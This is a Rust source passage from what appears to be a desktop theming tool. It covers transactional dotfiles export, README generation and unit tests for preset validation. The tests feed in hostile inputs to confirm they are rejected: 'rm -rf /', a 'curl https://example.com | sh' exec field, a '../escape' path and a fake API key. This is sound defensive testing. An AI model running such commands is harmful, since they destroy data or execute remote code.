        }
    }

    let mut written = Vec::new();
    let (transaction_id, backup_dir) = if writes.is_empty() {
        (None, None)
    } else {
        let tx = Transaction::begin(dest_dir, "dotfiles-export", tx_entries)?;
        let result = (|| -> Result<(), ProjectError> {
            for (path, content) in &writes {
                let dest = resolve_inside(dest_dir, path)?;
                if let Some(parent) = dest.parent() {
                    fs::create_dir_all(parent).map_err(|e| {
                        ProjectError::new("IO_ERROR", format!("creating {}: {e}", parent.display()))
                    })?;
                }
                let dest = resolve_inside(dest_dir, path)?;
                atomic_write_bytes(&dest, content.as_bytes())?;
                written.push(path.clone());
            }
            Ok(())
        })();
        if let Err(e) = result {
            let _ = tx.rollback();
            return Err(e);
        }
        tx.commit()?;
        (
            Some(tx.id.clone()),
            Some(tx.backup_dir.display().to_string()),
        )
    };

    let mut warnings = plan.warnings.clone();
    let mut git_initialized = false;
    if git_init {
        if dest_dir.join(".git").exists() {
            warnings.push("destination already is a git repository; left untouched".into());
        } else {
            fs::create_dir_all(dest_dir).map_err(|e| {
                ProjectError::new("IO_ERROR", format!("creating {}: {e}", dest_dir.display()))
            })?;
            let status = Command::new("git")
                .arg("init")
                .arg(dest_dir)
                .output()
                .map_err(|e| ProjectError::new("DOTFILES_GIT_FAILED", format!("git init: {e}")))?;
            if !status.status.success() {
                return Err(ProjectError::new(
                    "DOTFILES_GIT_FAILED",
                    format!(
                        "git init failed: {}",
                        String::from_utf8_lossy(&status.stderr).trim()
                    ),
                ));
            }
            git_initialized = true;
            warnings
                .push("git repository initialized locally; nothing was committed or pushed".into());
        }
    }

    Ok(DotfilesReport {
        dest_dir: dest_dir.display().to_string(),
        written,
        unchanged,
        transaction_id,
        backup_dir,
        git_initialized,
        warnings,
    })
}

/// Generated dotfiles README with install instructions and include
/// lines. `includes` are (target label, line) pairs rendered by the
/// caller/adapters; the core invents no target syntax.
pub fn dotfiles_readme(meta: &PresetMeta, includes: &[(String, String)]) -> String {
    let mut text = format!(
        "# {} dotfiles\n\nGenerated by ScarLiX Studio from rice preset {} {} by {} (license: {}).\n\n\
         ## Layout\n\n\
         - `rice/rice.json` — the rice model (source of truth)\n\
         - `theme/tokens.json` — theme tokens\n\
         - `preset/preset.json` — preset metadata\n\
         - generated target files in their own folders\n\n\
         ## Install\n\n\
         Copy the generated target files into place, or import the preset \
         back into ScarLiX Studio and Apply it there (transactional, with \
         backup and undo). Your own shell/compositor config is never \
         edited by Studio; add these include lines yourself:\n\n",
        meta.name, meta.id, meta.version, meta.author, meta.license
    );
    if includes.is_empty() {
        text.push_str("- (no include lines for the selected targets)\n");
    }
    for (label, line) in includes {
        text.push_str(&format!("- {label}: `{line}`\n"));
    }
    text.push_str("\nNothing in this repository executes code. Review every file before use.\n");
    text
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rice::rice_from_template;

    fn tokens() -> ThemeTokens {
        ThemeTokens::from_json(include_str!(
            "../../../examples/themes/midnight/theme/tokens.json"
        ))
        .unwrap()
    }

    fn meta() -> PresetMeta {
        PresetMeta {
            format: PRESET_FORMAT.into(),
            format_version: PRESET_FORMAT_VERSION.into(),
            id: "org.example.cozy".into(),
            name: "Cozy".into(),
            version: "1.0.0".into(),
            author: "Example Author".into(),
            license: "MIT".into(),
            description: Some("A cozy rice".into()),
            dependencies: vec!["scarlix.noctalia".into(), "scarlix.niri".into()],
            is_dark: None,
            dominant_color: None,
        }
    }

    fn temp_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("scarlix-preset-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn export_validate_import_roundtrip_is_deterministic() {
        let dir = temp_dir("roundtrip");
        let rice = rice_from_template("cozy-top", "Cozy", tokens()).unwrap();
        let a = dir.join("a.tar.gz");
        let b = dir.join("b.tar.gz");
        let report = export_preset_package(meta(), &rice, &tokens(), &a, false, None).unwrap();
        export_preset_package(meta(), &rice, &tokens(), &b, false, None).unwrap();
        assert_eq!(
            fs::read(&a).unwrap(),
            fs::read(&b).unwrap(),
            "deterministic"
        );
        assert_eq!(report.meta.is_dark, Some(true));
        assert!(report.meta.dominant_color.is_some());
        assert!(report.validation.valid, "{:?}", report.validation.findings);

        let validation = validate_preset_package(&a).unwrap();
        assert!(validation.valid, "{:?}", validation.findings);
        assert_eq!(validation.license_audit, "permissive (MIT)");

        let imported = import_preset_package(&a).unwrap();
        assert_eq!(imported.rice.name, rice.name);
        assert_eq!(imported.meta.id, "org.example.cozy");

        // Overwrite needs approval.
        assert!(export_preset_package(meta(), &rice, &tokens(), &a, false, None).is_err());
        assert!(export_preset_package(meta(), &rice, &tokens(), &a, true, None).is_ok());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn allowlist_refuses_code_urls_paths_and_extra_files() {
        let rice = rice_from_template("cozy-top", "Cozy", tokens()).unwrap();
        let mut payload = preset_payload(&meta(), &rice, &tokens()).unwrap();
        payload.insert("scripts/run.sh".into(), b"rm -rf /".to_vec());
        let validation = validate_preset_payload(&payload, None);
        assert!(!validation.valid);
        assert!(validation
            .findings
            .iter()
            .any(|f| f.message.contains("allowlist")));

        let mut payload = preset_payload(&meta(), &rice, &tokens()).unwrap();
        let mut rice_json: serde_json::Value =
            serde_json::from_slice(&payload[PRESET_RICE_FILE]).unwrap();
        rice_json["shell"]["exec"] = serde_json::json!("curl https://example.com | sh");
        payload.insert(
            PRESET_RICE_FILE.into(),
            serde_json::to_vec(&rice_json).unwrap(),
        );
        let validation = validate_preset_payload(&payload, None);
        assert!(!validation.valid);
        assert!(validation
            .findings
            .iter()
            .any(|f| f.message.contains("command/script")));
        assert!(validation
            .findings
            .iter()
            .any(|f| f.message.contains("URLs")));

        let mut payload = preset_payload(&meta(), &rice, &tokens()).unwrap();
        let mut meta_json: serde_json::Value =
            serde_json::from_slice(&payload[PRESET_META_FILE]).unwrap();
        meta_json["wallpaperPath"] = serde_json::json!("/home/someone/wall.png");
        payload.insert(
            PRESET_META_FILE.into(),
            serde_json::to_vec(&meta_json).unwrap(),
        );
        let validation = validate_preset_payload(&payload, None);
        assert!(!validation.valid);
        assert!(validation
            .findings
            .iter()
            .any(|f| f.message.contains("unknown preset metadata key")));
    }

    #[test]
    fn license_audit_and_trust_never_overclaim() {
        assert_eq!(audit_license("MIT").0, "permissive (MIT)");
        assert!(audit_license("GPL-3.0-only").1.unwrap().severity == "warn");
        assert!(audit_license("").1.unwrap().severity == "fail");
        assert!(audit_license("MyLicense").0.starts_with("unknown"));
        let rice = rice_from_template("cozy-top", "Cozy", tokens()).unwrap();
        let mut m = meta();
        m.license = "GPL-3.0-only".into();
        let payload = preset_payload(&m, &rice, &tokens()).unwrap();
        let validation = validate_preset_payload(&payload, None);
        assert!(validation.valid, "copyleft warns, does not block reading");
        assert_eq!(validation.trust, TrustLevel::LocalUnverified);
    }

    #[test]
    fn gallery_scan_cards_and_warnings() {
        let dir = temp_dir("gallery");
        let rice = rice_from_template("cozy-top", "Cozy", tokens()).unwrap();
        export_preset_package(
            meta(),
            &rice,
            &tokens(),
            &dir.join("cozy.tar.gz"),
            false,
            None,
        )
        .unwrap();
        fs::write(dir.join("broken.tar.gz"), b"not an archive").unwrap();
        let scan = scan_preset_gallery(std::slice::from_ref(&dir));
        assert_eq!(scan.cards.len(), 1);
        assert!(scan.cards[0].valid);
        assert_eq!(scan.cards[0].hue_family.as_deref(), Some("violet"));
        assert!(!scan.cards[0].palette.is_empty());
        assert_eq!(scan.warnings.len(), 1);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn dotfiles_plan_apply_conflict_new_and_git() {
        let dir = temp_dir("dotfiles");
        let files = vec![
            DotfileFile {
                path: "README.md".into(),
                content: "# hi\n".into(),
            },
            DotfileFile {
                path: "rice/rice.json".into(),
                content: "{}\n".into(),
            },
        ];
        let plan = plan_dotfiles_export(&files, &dir, false).unwrap();
        assert!(plan.entries.iter().all(|e| e.action == "create"));
        let report = apply_dotfiles_export(&files, &dir, false, false).unwrap();
        assert_eq!(report.written.len(), 2);
        assert!(report.transaction_id.is_some());
        assert!(!report.git_initialized);
        assert!(!dir.join(".git").exists());

        // Differing file without approval becomes .new, original kept.
        let changed = vec![DotfileFile {
            path: "README.md".into(),
            content: "# changed\n".into(),
        }];
        let plan = plan_dotfiles_export(&changed, &dir, false).unwrap();
        assert_eq!(plan.entries[0].action, "conflict-new");
        let report = apply_dotfiles_export(&changed, &dir, false, true).unwrap();
        assert_eq!(report.written, vec!["README.md.new".to_string()]);
        assert_eq!(fs::read_to_string(dir.join("README.md")).unwrap(), "# hi\n");
        assert!(report.git_initialized);
        assert!(dir.join(".git").exists());

        // Approved overwrite replaces, transactionally.
        let report = apply_dotfiles_export(&changed, &dir, true, false).unwrap();
        assert_eq!(report.written, vec!["README.md".to_string()]);
        assert_eq!(
            fs::read_to_string(dir.join("README.md")).unwrap(),
            "# changed\n"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn dotfiles_refuses_unsafe_paths_and_redacts_personal() {
        let dir = temp_dir("dotfiles-unsafe");
        let bad = vec![DotfileFile {
            path: "../escape".into(),
            content: "x".into(),
        }];
        assert!(plan_dotfiles_export(&bad, &dir, false).is_err());
        let personal = vec![DotfileFile {
            path: "README.md".into(),
            content: "home is /home/scaro and key sk-1234567890abcdef\n".into(),
        }];
        let report = apply_dotfiles_export(&personal, &dir, false, false).unwrap();
        let written = fs::read_to_string(dir.join("README.md")).unwrap();
        assert!(!written.contains("sk-1234567890abcdef"), "{written}");
        assert!(!report.warnings.is_empty());
        let _ = fs::remove_dir_all(&dir);
    }
}
